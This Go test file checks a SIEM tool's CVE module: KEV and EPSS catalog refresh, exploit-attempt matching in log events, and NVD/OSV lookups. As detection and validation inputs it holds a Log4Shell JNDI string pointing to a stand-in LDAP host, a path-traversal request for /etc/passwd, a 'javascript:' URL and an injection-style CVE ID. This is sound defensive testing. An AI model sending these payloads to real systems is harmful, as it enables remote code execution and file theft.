package cve

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"siemlite/pkg/enrich"
	"siemlite/pkg/ocsf"
	"siemlite/pkg/storage"
)

// fakeNet answers requests from a map of URL to status and body.
type fakeNet struct {
	mu    sync.Mutex
	pages map[string]page
	asked []string
}

type page struct {
	status int
	body   []byte
}

func (f *fakeNet) set(url string, status int, body []byte) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.pages[url] = page{status, body}
}

func (f *fakeNet) RoundTrip(r *http.Request) (*http.Response, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.asked = append(f.asked, r.URL.String())
	p, ok := f.pages[r.URL.String()]
	if !ok {
		p = page{http.StatusNotFound, []byte("{}")}
	}
	return &http.Response{StatusCode: p.status, Status: http.StatusText(p.status), Body: io.NopCloser(bytes.NewReader(p.body)), Header: http.Header{}}, nil
}

func kevJSON(t *testing.T, ids ...string) []byte {
	t.Helper()
	var vulns []map[string]any
	for _, id := range ids {
		vulns = append(vulns, map[string]any{"cveID": id, "vendorProject": "Apache", "product": "Log4j2",
			"vulnerabilityName": "Name of " + id, "shortDescription": "What " + id + " is.", "requiredAction": "Apply updates.",
			"dateAdded": "2021-12-10", "dueDate": "2021-12-24", "knownRansomwareCampaignUse": "Known", "cwes": []string{"CWE-20", "CWE-502"}})
	}
	b, _ := json.Marshal(map[string]any{"catalogVersion": "2026.12.10", "count": len(ids), "vulnerabilities": vulns})
	return b
}

func epssGz(t *testing.T, rows string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	io.WriteString(zw, "#model_version:v2026.06.15,score_date:2026-12-10T12:00:21Z\ncve,epss,percentile\n"+rows)
	zw.Close()
	return buf.Bytes()
}

func newTest(t *testing.T) (*Service, *storage.Repository, *fakeNet) {
	t.Helper()
	ctx := context.Background()
	db, err := storage.Open(ctx, storage.Options{Path: filepath.Join(t.TempDir(), "t.db")})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { db.Close() })
	repo := storage.NewRepository(db)
	net := &fakeNet{pages: map[string]page{}}
	return NewService(repo, Config{HTTPClient: &http.Client{Transport: net}}), repo, net
}

func event(raw, src string) *ocsf.Event {
	return &ocsf.Event{Time: 1765400000000, RawData: raw, SrcEndpoint: &ocsf.Endpoint{IP: src}}
}

func TestCatalogRankedByEPSS(t *testing.T) {
	ctx := context.Background()
	svc, repo, net := newTest(t)
	net.set(KEVURL, 200, kevJSON(t, "CVE-2021-44228", "CVE-2017-9841", "CVE-2014-6271"))
	net.set(EPSSURL, 200, epssGz(t, "CVE-1999-0001,0.04,0.92\nCVE-2014-6271,0.5,0.97\nCVE-2021-44228,0.99999,1.0\n"))
	svc.Refresh(ctx)
	st, err := svc.State(ctx)
	if err != nil || st.Error != "" || st.EPSSError != "" || st.Count != 3 || st.CatalogVersion != "2026.12.10" || st.EPSSDate != "2026-12-10" || !st.Enabled {
		t.Fatalf("state = %+v %v", st, err)
	}
	items, total, err := repo.ListCVEs(ctx, storage.CVEFilter{})
	if err != nil || total != 3 {
		t.Fatalf("list = %d %v", total, err)
	}
	if got := []string{items[0].CVE, items[1].CVE, items[2].CVE}; strings.Join(got, " ") != "CVE-2021-44228 CVE-2014-6271 CVE-2017-9841" {
		t.Errorf("order = %v; want highest EPSS first, unscored last", got)
	}
	if it := items[0]; !it.Ransomware || len(it.CWEs) != 2 || it.EPSSPct == nil || *it.EPSSPct != 1 || it.Name != "Name of CVE-2021-44228" {
		t.Errorf("entry = %+v", it)
	}
	if items, total, _ := repo.ListCVEs(ctx, storage.CVEFilter{Query: "6271"}); total != 1 || items[0].CVE != "CVE-2014-6271" {
		t.Errorf("search = %d", total)
	}

	// Scores that fail to download keep the old ones; a broken catalog keeps the old catalog.
	net.set(EPSSURL, 500, nil)
	svc.Refresh(ctx)
	items, _, _ = repo.ListCVEs(ctx, storage.CVEFilter{})
	if st, _ := svc.State(ctx); st.EPSSError == "" || st.Error != "" || items[0].EPSS == nil || *items[0].EPSS != 0.99999 {
		t.Errorf("after a failed EPSS download: %+v, top %+v", st, items[0])
	}
	net.set(KEVURL, 200, []byte(`{"vulnerabilities":[]}`))
	svc.Refresh(ctx)
	if st, _ := svc.State(ctx); st.Error == "" || st.Count != 3 {
		t.Errorf("an empty catalog replaced the stored one: %+v", st)
	}
	if _, total, _ := repo.ListCVEs(ctx, storage.CVEFilter{}); total != 3 {
		t.Errorf("catalog has %d entries after a broken download", total)
	}

	// Switched off, nothing is downloaded when due.
	if err := svc.SetEnabled(ctx, false); err != nil {
		t.Fatal(err)
	}
	before := len(net.asked)
	svc.cfg.Interval = 1
	svc.refreshIfDue(ctx)
	if len(net.asked) != before {
		t.Errorf("downloaded while switched off")
	}
}

func TestMatcherFindsAttempts(t *testing.T) {
	ctx := context.Background()
	svc, repo, _ := newTest(t)
	m := svc.Matcher

	// Before the catalog is downloaded, signatures still work; named CVEs need the catalog.
	var d enrich.Data
	m.Enrich(event(`GET /?q=${jndi:ldap://x/a} HTTP/1.1`, "203.0.113.9"), &d)
	if len(d.Exploits) != 1 || d.Exploits[0].CVE != "CVE-2021-44228" || d.Exploits[0].How != "signature" || d.Empty() {
		t.Fatalf("exploits = %+v", d.Exploits)
	}
	d = enrich.Data{}
	m.Enrich(event(`ET EXPLOIT Apache log4j RCE Attempt (CVE-2021-44228)`, "203.0.113.9"), &d)
	if len(d.Exploits) != 0 {
		t.Errorf("named CVE matched with no catalog: %+v", d.Exploits)
	}

	m.SetCatalog(map[string]string{"CVE-2021-44228": "Apache Log4j2 Remote Code Execution Vulnerability", "CVE-2017-9841": "PHPUnit Command Injection Vulnerability"})
	d = enrich.Data{}
	m.Enrich(event(`[1:2034647:3] ET EXPLOIT Apache log4j RCE Attempt (cve-2021-44228) and CVE-2021-44228 and CVE-2020-0001`, "198.51.100.4"), &d)
	if len(d.Exploits) != 1 || d.Exploits[0].How != "named" || d.Exploits[0].Name != "Apache Log4j2 Remote Code Execution Vulnerability" {
		t.Errorf("named = %+v; want the catalog CVE once, not the unlisted one", d.Exploits)
	}
	// A signature for a CVE that left the catalog is dropped.
	d = enrich.Data{}
	m.Enrich(event(`GET /cgi-bin/.%2e/.%2e/etc/passwd`, "198.51.100.4"), &d)
	if len(d.Exploits) != 0 {
		t.Errorf("signature for an unlisted CVE matched: %+v", d.Exploits)
	}
	// SIEMLite's own audit events can name a CVE without an attack.
	d = enrich.Data{}
	audit := event(`admin fetched NVD details for CVE-2021-44228 ${jndi:x}`, "")
	audit.Audit = true
	m.Enrich(audit, &d)
	if len(d.Exploits) != 0 {
		t.Errorf("own audit event matched: %+v", d.Exploits)
	}
	// A sender claiming to be SIEMLite is still checked: only pkg/audit's mark counts.
	var forged ocsf.Event
	if err := json.Unmarshal([]byte(`{"time":1765400000000,"raw_data":"GET /?x=${jndi:ldap://x/a}","audit":true,
		"metadata":{"product":{"name":"SIEMLite","vendor_name":"SIEMLite"}}}`), &forged); err != nil {
		t.Fatal(err)
	}
	d = enrich.Data{}
	m.Enrich(&forged, &d)
	if len(d.Exploits) != 1 {
		t.Errorf("an event claiming to be SIEMLite's own wasn't checked: %+v", d.Exploits)
	}

	if err := m.Flush(ctx, repo); err != nil {
		t.Fatal(err)
	}
	items, total, err := repo.ListCVEs(ctx, storage.CVEFilter{Seen: true})
	if err != nil || total != 1 || items[0].Hits != 3 || items[0].LastSrcIP != "198.51.100.4" || items[0].InCatalog {
		t.Fatalf("seen = %+v %d %v", items, total, err)
	}
	if err := m.Flush(ctx, repo); err != nil { // nothing new: no change
		t.Fatal(err)
	}
	if items, _, _ = repo.ListCVEs(ctx, storage.CVEFilter{Seen: true}); items[0].Hits != 3 {
		t.Errorf("hits = %d after an empty flush", items[0].Hits)
	}
}

func TestLookups(t *testing.T) {
	ctx := context.Background()
	svc, repo, net := newTest(t)
	net.set(KEVURL, 200, kevJSON(t, "CVE-2021-44228"))
	net.set(EPSSURL, 200, epssGz(t, "CVE-2021-44228,0.9,0.99\n"))
	svc.Refresh(ctx)

	nvd := `{"vulnerabilities":[{"cve":{"id":"CVE-2021-44228","vulnStatus":"Analyzed","published":"2021-12-10T10:15:09.143",
		"descriptions":[{"lang":"es","value":"no"},{"lang":"en","value":"Apache Log4j2 JNDI features..."}],
		"metrics":{"cvssMetricV31":[{"source":"other@x","type":"Secondary","cvssData":{"version":"3.1","vectorString":"CVSS:3.1/AV:N","baseScore":9.0,"baseSeverity":"CRITICAL"}},
			{"source":"nvd@nist.gov","type":"Primary","cvssData":{"version":"3.1","vectorString":"CVSS:3.1/AV:N/AC:L","baseScore":10.0,"baseSeverity":"CRITICAL"}}],
			"cvssMetricV2":[{"source":"nvd@nist.gov","type":"Primary","cvssData":{"version":"2.0","baseScore":9.3},"baseSeverity":"HIGH"}]},
		"weaknesses":[{"description":[{"lang":"en","value":"CWE-502"},{"lang":"en","value":"NVD-CWE-Other"}]}],
		"references":[{"url":"https://logging.apache.org/log4j/2.x/security.html","tags":["Vendor Advisory"]},{"url":"javascript:alert(1)"}]}}]}`
	net.set(NVDURL+"CVE-2021-44228", 200, []byte(nvd))
	res, err := svc.Lookup(ctx, "cve-2021-44228", "nvd")
	if err != nil {
		t.Fatal(err)
	}
	var n NVDDetails
	json.Unmarshal(res.Body, &n)
	if n.Description != "Apache Log4j2 JNDI features..." || len(n.CVSS) != 3 || n.CVSS[0].Score != 10 || n.CVSS[2].Severity != "HIGH" ||
		len(n.CWEs) != 1 || len(n.References) != 1 || n.URL != "https://nvd.nist.gov/vuln/detail/CVE-2021-44228" {
		t.Errorf("nvd = %+v", n)
	}

	osv := `{"id":"CVE-2021-44228","summary":"","details":"Apache Log4j2...","aliases":["GHSA-jfh8-c2jp-5v3q"],
		"affected":[{"package":{"ecosystem":"Maven","name":"org.apache.logging.log4j:log4j-core"},"ranges":[{"events":[{"introduced":"2.0"},{"fixed":"2.15.0"}]}]}],
		"references":[{"type":"ADVISORY","url":"https://github.com/advisories/GHSA-jfh8-c2jp-5v3q"}]}`
	net.set(OSVURL+"CVE-2021-44228", 200, []byte(osv))
	res, err = svc.Lookup(ctx, "CVE-2021-44228", "osv")
	if err != nil {
		t.Fatal(err)
	}
	var o OSVDetails
	json.Unmarshal(res.Body, &o)
	if o.Details != "Apache Log4j2..." || len(o.Aliases) != 1 || len(o.Affected) != 1 || o.Affected[0].Fixed[0] != "2.15.0" || o.References[0].Tags[0] != "advisory" {
		t.Errorf("osv = %+v", o)
	}

	items, _, _ := repo.ListCVEs(ctx, storage.CVEFilter{})
	if len(items[0].Lookups) != 2 || items[0].Lookups["nvd"].FetchedAt == 0 {
		t.Errorf("lookups kept = %+v", items[0].Lookups)
	}

	var le *LookupError
	if _, err := svc.Lookup(ctx, "CVE-2017-9841", "osv"); !asLookup(err, &le) || le.Status != 404 || !strings.Contains(le.Msg, "OSV has no record") {
		t.Errorf("missing OSV record = %v", err)
	}
	net.set(NVDURL+"CVE-2017-9841", 403, nil)
	if _, err := svc.Lookup(ctx, "CVE-2017-9841", "nvd"); !asLookup(err, &le) || le.Status != 429 {
		t.Errorf("rate limited = %v", err)
	}
	if _, err := svc.Lookup(ctx, "CVE-2017-9841 OR 1", "nvd"); !asLookup(err, &le) || le.Status != 400 {
		t.Errorf("bad id = %v", err)
	}
	if _, err := svc.Lookup(ctx, "CVE-2017-9841", "google"); !asLookup(err, &le) || le.Status != 400 {
		t.Errorf("bad source = %v", err)
	}
}

func asLookup(err error, le **LookupError) bool {
	e, ok := err.(*LookupError)
	*le = e
	return ok
}
